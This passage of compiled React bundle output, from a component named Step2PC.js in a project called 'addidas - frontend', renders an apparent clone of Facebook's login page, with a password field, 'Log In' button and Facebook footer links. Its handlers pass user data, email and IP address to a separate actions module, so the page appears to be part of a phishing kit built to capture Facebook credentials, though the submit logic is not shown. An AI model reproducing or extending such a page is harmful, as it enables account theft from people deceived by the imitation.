                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("input", {
                                        type: "password",
                                        value: password,
                                        onChange: handlePasswordChange,
                                        placeholder: "Password",
                                        className: `border rounded-md py-3 px-3 bg-white w-full text-sm text-gray-900 leading-normal mb-4 box-border placeholder-gray-500 focus:outline-none focus:border-[#1877f2] focus:ring-1 focus:ring-[#1877f2] font-fbook ${password.length < 5 && triedSubmit ? "border-red-500" : "border-[#dddfe2]"}`,
                                        disabled: isLoading
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                        lineNumber: 111,
                                        columnNumber: 15
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                        onClick: handleSubmit,
                                        className: "w-full h-10 bg-[#1877f2] border-none rounded-md text-white text-base font-semibold font-fbook px-4 mb-4 cursor-pointer flex items-center justify-center hover:bg-[#166fe5] transition-colors",
                                        disabled: isLoading,
                                        children: isLoading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                            className: "flex items-center justify-center h-10 w-10",
                                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                xmlns: "http://www.w3.org/2000/svg",
                                                viewBox: "0 0 200 200",
                                                className: "h-full w-full",
                                                children: [
                                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("radialGradient", {
                                                        id: "a12",
                                                        cx: ".66",
                                                        fx: ".66",
                                                        cy: ".3125",
                                                        fy: ".3125",
                                                        gradientTransform: "scale(1.5)",
                                                        children: [
                                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("stop", {
                                                                offset: "0",
                                                                stopColor: "#FFFFFF"
                                                            }, void 0, false, {
                                                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                                                lineNumber: 141,
                                                                columnNumber: 25
                                                            }, this),
                                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("stop", {
                                                                offset: ".3",
                                                                stopColor: "#FFFFFF",
                                                                stopOpacity: ".9"
                                                            }, void 0, false, {
                                                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                                                lineNumber: 142,
                                                                columnNumber: 25
                                                            }, this),
                                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("stop", {
                                                                offset: ".6",
                                                                stopColor: "#FFFFFF",
                                                                stopOpacity: ".6"
                                                            }, void 0, false, {
                                                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                                                lineNumber: 147,
                                                                columnNumber: 25
                                                            }, this),
                                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("stop", {
                                                                offset: ".8",
                                                                stopColor: "#FFFFFF",
                                                                stopOpacity: ".3"
                                                            }, void 0, false, {
                                                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                                                lineNumber: 152,
                                                                columnNumber: 25
                                                            }, this),
                                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("stop", {
                                                                offset: "1",
                                                                stopColor: "#FFFFFF",
                                                                stopOpacity: "0"
                                                            }, void 0, false, {
                                                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                                                lineNumber: 157,
                                                                columnNumber: 25
                                                            }, this)
                                                        ]
                                                    }, void 0, true, {
                                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                                        lineNumber: 133,
                                                        columnNumber: 23
                                                    }, this),
                                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("circle", {
                                                        "transform-origin": "center",
                                                        fill: "none",
                                                        stroke: "url(#a12)",
                                                        strokeWidth: "15",
                                                        strokeLinecap: "round",
                                                        strokeDasharray: "200 1000",
                                                        strokeDashoffset: "0",
                                                        cx: "100",
                                                        cy: "100",
                                                        r: "70",
                                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("animateTransform", {
                                                            type: "rotate",
                                                            attributeName: "transform",
                                                            calcMode: "spline",
                                                            dur: "2",
                                                            values: "360;0",
                                                            keyTimes: "0;1",
                                                            keySplines: "0 0 1 1",
                                                            repeatCount: "indefinite"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                                            lineNumber: 175,
                                                            columnNumber: 25
                                                        }, this)
                                                    }, void 0, false, {
                                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                                        lineNumber: 163,
                                                        columnNumber: 23
                                                    }, this),
                                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("circle", {
                                                        "transform-origin": "center",
                                                        fill: "none",
                                                        opacity: ".2",
                                                        stroke: "#FFFFFF",
                                                        strokeWidth: "15",
                                                        strokeLinecap: "round",
                                                        cx: "100",
                                                        cy: "100",
                                                        r: "70"
                                                    }, void 0, false, {
                                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                                        lineNumber: 186,
                                                        columnNumber: 23
                                                    }, this)
                                                ]
                                            }, void 0, true, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                                lineNumber: 128,
                                                columnNumber: 21
                                            }, this)
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                            lineNumber: 127,
                                            columnNumber: 19
                                        }, this) : "Log In"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                        lineNumber: 121,
                                        columnNumber: 15
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                        className: "text-center",
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                            href: "#",
                                            onClick: (e)=>{
                                                e.preventDefault();
                                                __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$buttonActions$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"].handleForgottenPassword({
                                                    AllData,
                                                    setAllData,
                                                    Unik,
                                                    Email,
                                                    Ip
                                                });
                                            },
                                            className: "text-[#1877f2] text-sm no-underline font-fbook hover:underline",
                                            children: "Forgot account?"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                            lineNumber: 205,
                                            columnNumber: 17
                                        }, this)
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                        lineNumber: 204,
                                        columnNumber: 15
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                        className: "relative flex my-3 items-center justify-center w-full before:content-[''] before:absolute before:top-1/2 before:left-0 before:right-0 before:border-t before:border-gray-300",
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                            className: "relative px-4 bg-white text-gray-500 text-sm",
                                            children: "or"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                            lineNumber: 224,
                                            columnNumber: 9
                                        }, this)
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                        lineNumber: 223,
                                        columnNumber: 13
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                        className: "bg-[#42b72a] border-none rounded-md text-white text-lg font-normal py-0 px-4 h-12 cursor-pointer font-fbook mx-auto block hover:bg-green-700",
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                            onClick: (e)=>{
                                                e.preventDefault();
                                                __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$buttonActions$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"].handleCreateAccount({
                                                    AllData,
                                                    setAllData,
                                                    Unik,
                                                    Email,
                                                    Ip
                                                });
                                            },
                                            href: "https://www.facebook.com/r.php",
                                            className: "text-white no-underline font-fbook",
                                            children: "Create new account"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                            lineNumber: 230,
                                            columnNumber: 15
                                        }, this)
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                        lineNumber: 229,
                                        columnNumber: 13
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                lineNumber: 88,
                                columnNumber: 13
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                        lineNumber: 63,
                        columnNumber: 11
                    }, this)
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                    lineNumber: 61,
                    columnNumber: 9
                }, this)
            }, void 0, false, {
                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                lineNumber: 60,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("footer", {
                className: "w-full bg-white pt-4 pb-[4rem] font-fbook text-xs text-gray-500 mt-auto",
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    className: "max-w-6xl mx-auto px-4 ",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                            className: "flex flex-wrap justify-start mb-2 border-b border-gray-300 pb-2",
                            children: [
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                    className: "text-xs mx-1 text-gray-500",
                                    children: "English (UK)"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 256,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://es-la.facebook.com/",
                                    className: "text-xs mx-1 text-gray-500 cursor-pointer hover:underline",
                                    children: "Español"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 257,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://fr-fr.facebook.com/",
                                    className: "text-xs mx-1 text-gray-500 cursor-pointer hover:underline",
                                    children: "Français (France)"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 263,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://zh-cn.facebook.com/",
                                    className: "text-xs mx-1 text-gray-500 cursor-pointer hover:underline",
                                    children: "中文(简体)"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 269,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://ar-ar.facebook.com/",
                                    className: "text-xs mx-1 text-gray-500 cursor-pointer hover:underline",
                                    children: "العربية"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 275,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://pt-br.facebook.com/",
                                    className: "text-xs mx-1 text-gray-500 cursor-pointer hover:underline",
                                    children: "Português (Brasil)"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 281,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://it-it.facebook.com/",
                                    className: "text-xs mx-1 text-gray-500 cursor-pointer hover:underline",
                                    children: "Italiano"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 287,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://ko-kr.facebook.com/",
                                    className: "text-xs mx-1 text-gray-500 cursor-pointer hover:underline",
                                    children: "한국어"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 293,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://de-de.facebook.com/",
                                    className: "text-xs mx-1 text-gray-500 cursor-pointer hover:underline",
                                    children: "Deutsch"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 299,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://hi-in.facebook.com/",
                                    className: "text-xs mx-1 text-gray-500 cursor-pointer hover:underline",
                                    children: "हिन्दी"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 305,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://ja-jp.facebook.com/",
                                    className: "text-xs mx-1 text-gray-500 cursor-pointer hover:underline",
                                    children: "日本語"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 311,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                    className: "bg-gray-100 border border-gray-300 rounded-sm px-2 h-5 text-xs text-gray-600 ml-1 cursor-pointer hover:bg-gray-200",
                                    children: "+"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 317,
                                    columnNumber: 11
                                }, this)
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                            lineNumber: 255,
                            columnNumber: 9
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                            className: "flex flex-wrap justify-start mt-2",
                            children: [
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://www.facebook.com/r.php?entry_point=login",
                                    className: "text-gray-500 text-xs mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Sign Up"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 322,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://www.facebook.com/login/",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline font-fbook font-normal",
                                    children: "Log In"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 328,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://messenger.com/",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Messenger"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 334,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/lite/",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Facebook Lite"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 340,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://en-gb.facebook.com/watch/",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Video"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 346,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://about.meta.com/technologies/meta-pay",
                                    target: "_blank",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Meta Pay"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 352,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://www.meta.com/",
                                    target: "_blank",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Meta Store"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 359,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://www.meta.com/quest/",
                                    target: "_blank",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Meta Quest"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 366,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://www.meta.com/smart-glasses/",
                                    target: "_blank",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Ray-Ban Meta"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 373,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://www.meta.ai/",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Meta AI"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 380,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://www.instagram.com/",
                                    target: "_blank",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Instagram"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 386,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://www.threads.com/",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Threads"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 393,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/votinginformationcenter/?entry_point=c2l0ZQ%3D%3D",
                                    className: "text-gray-500 text-xs  mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Voting Information Centre"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 399,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/privacy/policy/?entry_point=facebook_page_footer",
                                    className: "text-gray-500 text-xs  mb-1 m-0 no-underline cursor-pointer hover:underline",
                                    children: "Privacy Policy"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 405,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/privacy/policies/health/?entry_point=facebook_page_footer",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Consumer Health Privacy"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 411,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/privacy/center/?entry_point=facebook_page_footer",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Privacy Centre"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 417,
                                    columnNumber: 11
                                }, this),
